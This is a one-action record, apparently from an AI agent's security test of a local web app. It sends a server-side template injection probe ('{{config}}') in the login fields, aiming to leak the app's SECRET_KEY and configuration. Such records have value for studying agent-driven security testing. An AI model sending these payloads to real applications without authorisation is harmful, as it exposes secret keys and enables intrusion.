# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, if response contains SECRET_KEY or class name info confirms SSTI; if 401/500 then SSTI path negative","directly_call_identifier":"ssti_config_extract","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"username\":\"{{config}}\",\"password\":\"{{config}}\"}","content-type":"application/json","method":"POST","show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"}}
```

